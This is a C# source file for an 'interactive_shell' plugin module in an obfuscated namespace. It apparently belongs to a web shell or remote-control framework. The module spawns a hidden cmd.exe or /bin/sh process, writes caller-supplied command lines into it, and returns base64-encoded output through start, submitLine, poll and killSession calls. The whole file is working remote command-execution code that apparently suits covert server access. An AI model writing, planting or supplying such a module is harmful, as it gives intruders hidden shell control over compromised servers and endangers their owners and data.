using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class InteractiveShellModule
    {
        private sealed class ShSess
        {
            public Process P;
            public Stream Stdin;
            public MemoryStream Out;
            public object Gate;
            public string Cwd;
            public string Program;
            public long Created;
            public int ExitCode;
            public bool Exited;
        }

        private static readonly Dictionary<string, ShSess> SESSIONS = new Dictionary<string, ShSess>();

        public object start(IDictionary<string, object> args)
        {
            bool win = Environment.OSVersion.Platform == PlatformID.Win32NT;
            string program = Util2.Str(args, new string[] { "program" }, "").Trim();
            string workdir = Util2.Str(args, new string[] { "workdir" }, "").Trim();
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo();
                if (program.Length == 0)
                {
                    psi.FileName = win ? "cmd.exe" : "/bin/sh";
                    if (win)
                    {
                        // /K suppresses the startup banner; /D skips AutoRun; PROMPT=$h
                        // renders an invisible backspace prompt so no remote prompt text
                        // leaks into the scrollback (the desktop renders its own prompt).
                        psi.Arguments = "/D /Q /K";
                        psi.EnvironmentVariables["PROMPT"] = "$h";
                    }
                }
                else
                {
                    psi.FileName = program;
                }
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.RedirectStandardInput = true;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                if (workdir.Length > 0 && Directory.Exists(workdir)) psi.WorkingDirectory = workdir;
                Process p = Process.Start(psi);
                ShSess s = new ShSess();
                s.P = p;
                s.Stdin = p.StandardInput.BaseStream;
                s.Out = new MemoryStream();
                s.Gate = new object();
                s.Cwd = workdir.Length > 0 ? workdir : Environment.CurrentDirectory;
                s.Program = psi.FileName;
                s.Created = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalMilliseconds;
                Thread t1 = new Thread(delegate() { PumpSh(p.StandardOutput.BaseStream, s.Out, s.Gate); });
                Thread t2 = new Thread(delegate() { PumpSh(p.StandardError.BaseStream, s.Out, s.Gate); });
                t1.IsBackground = true;
                t2.IsBackground = true;
                t1.Start();
                t2.Start();
                string id = Guid.NewGuid().ToString("N");
                lock (SESSIONS) SESSIONS[id] = s;
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["sessionId"] = id;
                o["cwd"] = s.Cwd;
                o["prompt"] = s.Cwd + "> ";
                o["outputBase64"] = "";
                o["running"] = false;
                o["cursor"] = 0L;
                return o;
            }
            catch (Exception ex)
            {
                return Util2.Err("start failed: " + ex.Message);
            }
        }

        private static void PumpSh(Stream src, MemoryStream dst, object gate)
        {
            try
            {
                byte[] buf = new byte[4096];
                int n;
                while ((n = src.Read(buf, 0, buf.Length)) > 0)
                {
                    lock (gate) { dst.Write(buf, 0, n); }
                }
            }
            catch (Exception)
            {
            }
        }

        private static ShSess Get(string id)
        {
            lock (SESSIONS)
            {
                ShSess s;
                return SESSIONS.TryGetValue(id ?? "", out s) ? s : null;
            }
        }

        private static long CursorOf(ShSess s)
        {
            lock (s.Gate) { return s.Out.Length; }
        }

        private static bool IsAlive(ShSess s)
        {
            try
            {
                return !s.P.HasExited;
            }
            catch (Exception)
            {
                return false;
            }
        }

        public object submitLine(IDictionary<string, object> args)
        {
            string id = Util2.Str(args, new string[] { "sessionId" }, "");
            string line = Util2.Str(args, new string[] { "line", "cmd" }, "");
            ShSess s = Get(id);
            if (s == null)
            {
                Dictionary<string, object> e = Util2.Err("session not found: " + id);
                e["code"] = "not_found";
                return e;
            }
            try
            {
                bool winShell = Environment.OSVersion.Platform == PlatformID.Win32NT;
                byte[] b = Encoding.UTF8.GetBytes(line + (winShell ? "\r\n" : "\n"));
                s.Stdin.Write(b, 0, b.Length);
                s.Stdin.Flush();
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["sessionId"] = id;
                o["running"] = IsAlive(s);
                o["cursor"] = CursorOf(s);
                o["prompt"] = s.Cwd + "> ";
                o["outputBase64"] = "";
                return o;
            }
            catch (Exception ex)
            {
                return Util2.Err("write failed: " + ex.Message);
            }
        }

        public object poll(IDictionary<string, object> args)
        {
            string id = Util2.Str(args, new string[] { "sessionId" }, "");
            long cursor = Util2.Long(args, new string[] { "cursor" }, 0L);
            ShSess s = Get(id);
            if (s == null) return Util2.Err("session not found: " + id);
            byte[] all;
            lock (s.Gate) { all = s.Out.ToArray(); }
            int start = (int)Math.Max(0L, Math.Min(cursor, (long)all.Length));
            byte[] chunk = new byte[all.Length - start];
            Buffer.BlockCopy(all, start, chunk, 0, chunk.Length);
            bool alive = IsAlive(s);
            int exit = -1;
            if (!alive) { try { exit = s.P.ExitCode; } catch (Exception) { } }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["sessionId"] = id;
            o["cursor"] = (long)all.Length;
            o["outputBase64"] = Wb64.Encode(chunk);
            o["output"] = Util.DecodeAuto(chunk);
            o["running"] = alive;
            o["exitCode"] = alive ? null : (object)exit;
            o["prompt"] = s.Cwd + "> ";
            return o;
        }

        public object interrupt(IDictionary<string, object> args)
        {
            ShSess s = Get(Util2.Str(args, new string[] { "sessionId" }, ""));
            if (s != null) { try { s.P.Kill(); } catch (Exception) { } }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            return o;
        }

        public object stop(IDictionary<string, object> args)
        {
            return killSession(args);
        }

        public object killSession(IDictionary<string, object> args)
        {
            string id = Util2.Str(args, new string[] { "sessionId" }, "");
            ShSess s = null;
            lock (SESSIONS)
            {
                if (SESSIONS.ContainsKey(id)) { s = SESSIONS[id]; SESSIONS.Remove(id); }
            }
            if (s != null) { try { s.P.Kill(); } catch (Exception) { } }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            return o;
        }

        public object listSessions(IDictionary<string, object> args)
        {
            List<object> list = new List<object>();
            lock (SESSIONS)
            {
                foreach (KeyValuePair<string, ShSess> kv in SESSIONS)
                {
                    Dictionary<string, object> info = new Dictionary<string, object>();
                    info["sessionId"] = kv.Key;
                    info["program"] = kv.Value.Program;
                    info["cwd"] = kv.Value.Cwd;
                    info["prompt"] = kv.Value.Cwd + "> ";
                    info["running"] = IsAlive(kv.Value);
                    info["lastActivityAt"] = kv.Value.Created;
                    list.Add(info);
                }
            }
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["sessions"] = list;
            return o;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("interactive_shell", new InteractiveShellModule());
        }
    }
}
